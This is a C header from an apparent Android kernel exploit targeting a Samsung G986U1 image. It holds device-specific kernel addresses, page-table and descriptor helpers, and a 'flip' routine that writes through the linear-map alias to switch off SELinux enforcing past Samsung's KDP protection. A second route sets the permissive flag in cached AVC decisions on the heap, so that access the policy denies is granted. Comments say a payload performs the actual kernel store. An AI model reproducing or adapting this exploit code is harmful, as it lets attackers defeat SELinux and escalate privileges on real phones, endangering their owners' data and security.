/* kdp_target.h - alias-only write target for SELinux enforcing, G986U1 image.
 *
 * Every constant here is either pinned (from the pinned vendor tree, see
 * ../vendor/PIN-linux-4.19.113-sm8250-86954d83.txt) or measured on this phone
 * (see ../selinux-permissive-verdict-20261213.txt and
 * ../selinux-direct-preflight-20261213.txt).  Nothing is guessed.
 *
 * The primitive builds a WRITE PLAN for one 32-bit store that goes only to the
 * linear-map alias of the byte, and executes it through a caller-supplied store
 * function.  The same code runs in the harness (store function records the call)
 * and in the payload (store function performs the write), so the path the
 * harness checks is the path the payload uses.
 */
#ifndef KDP_TARGET_H
#define KDP_TARGET_H

#include <stdint.h>

/* pinned, from arch/arm64/include/asm/memory.h lines 44, 50, 62, 63, 68 and
 * the y2q defconfig line 405 (VA_BITS 39, STRUCT_PAGE_MAX_SHIFT 6) */
#define KDP_PAGE_OFFSET    0xffffffc000000000ULL
#define KDP_VMEMMAP_SIZE   0x100000000ULL
#define KDP_VMEMMAP_START  (KDP_PAGE_OFFSET - KDP_VMEMMAP_SIZE)
#define KDP_PAGE_SHIFT     12U
#define KDP_STRUCT_PAGE    64U

/* measured on this phone */
#define KDP_PHYS_OFFSET    0x80000000ULL          /* memstart_addr */
#define KDP_ENFORCING_LINK 0xffffff800a4dd200ULL  /* nm over the shipped vmlinux.elf */
#define KDP_KIMAGE_VOFF    0xffffff7f68000000ULL  /* kimage_voffset, both boots sampled */

struct kdp_target {
  uint64_t phys;   /* physical address of the enforcing int */
  uint64_t alias;  /* PAGE_OFFSET + phys - PHYS_OFFSET */
  uint64_t page;   /* struct page address, VMEMMAP_START based */
  uint64_t word;   /* page + in-page offset: the write target */
};

enum kdp_write_kind {
  KDP_WRITE_DATA = 0,  /* the enforcing int, through the alias */
  KDP_WRITE_TABLE,     /* any page-table entry */
  KDP_WRITE_AP,        /* AP[2:1] bits of any descriptor */
  KDP_WRITE_DESCRIPTOR /* a block descriptor word */
};

struct kdp_write {
  enum kdp_write_kind kind;
  uint64_t addr;
  uint32_t size;
  uint32_t value;
};

#define KDP_MAX_WRITES 4

/* Fill out from a link address and a KASLR slide. */
void kdp_target_compute(uint64_t link, uint64_t slide, uint64_t voff,
                        struct kdp_target *out);

/* Decode a level-2 (2 MiB) block descriptor: base and AP[2]. */
uint64_t kdp_block_base(uint64_t descriptor);
int kdp_block_ap2(uint64_t descriptor);

/* True when the physical address is inside a block described that way. */
int kdp_in_block(uint64_t phys, uint64_t descriptor);

/* Plan exactly one alias store.  Returns 0 when the plan is alias-only, -1 when
 * it is not.  *faults is set when the modelled MMU would refuse the store. */
int kdp_flip_plan(const struct kdp_target *t, uint32_t value, uint64_t descriptor,
                  struct kdp_write *plan, int *faults);

/* The executed write mode: plan, then perform the single store with `store`
 * unless the model says the page refuses it.  Payload passes a real store
 * function; the harness passes a recording one.
 * Returns 0 stored, 1 refused by the KDP model, -1 not an alias-only plan. */
typedef void (*kdp_store_fn)(uint64_t addr, uint32_t size, uint32_t value, void *ctx);

int kdp_flip_execute(const struct kdp_target *t, uint32_t value, uint64_t descriptor,
                     kdp_store_fn store, void *ctx, struct kdp_write *plan,
                     unsigned *writes, int *faults);

/*
 * The AVC decision-cache route.  The per-node "permissive" flag lives in
 * ordinary heap (the node comes from a slab cache), so its address is outside
 * every KDP page.  Offsets and the decision rule come from the pinned tree:
 *   security/selinux/avc.c  struct avc_entry {ssid, tsid, tclass, avd}
 *                           struct av_decision {allowed, auditallow,
 *                           auditdeny, seqno, flags}
 *   security/selinux/include/security.h:249  AVD_FLAGS_PERMISSIVE 0x1
 *   security/selinux/avc.c:1102-1104        avc_denied returns 0 when the flag
 *                                           is set, then grants the request
 */
#define KDP_AVC_NODE_AVD_OFF    0xcULL
#define KDP_AVC_AVD_FLAGS_OFF   0x10ULL
#define KDP_AVC_NODE_FLAGS_OFF  (KDP_AVC_NODE_AVD_OFF + KDP_AVC_AVD_FLAGS_OFF)
#define KDP_AVD_FLAGS_PERMISSIVE 0x1U

struct kdp_avc_flip {
  uint64_t target;   /* node + 0x1c: the flags word of the cached decision */
  uint32_t before;
  uint32_t after;
};

/* Plan the one flag store.  Returns 0 when the target is outside the KDP page,
 * -1 when it is inside it (the guard refuses) or when node is 0. */
int kdp_avc_plan(uint64_t node, uintptr_t kdp_page, uint32_t flags_before,
                 struct kdp_avc_flip *out);

/* avc_denied() from security/selinux/avc.c:1102: 0 means the caller grants the
 * request, -13 (-EACCES) means it is denied. */
int kdp_avc_decision(uint32_t enforced, uint32_t flags, uint32_t allowed,
                     uint32_t requested);

#endif /* KDP_TARGET_H */
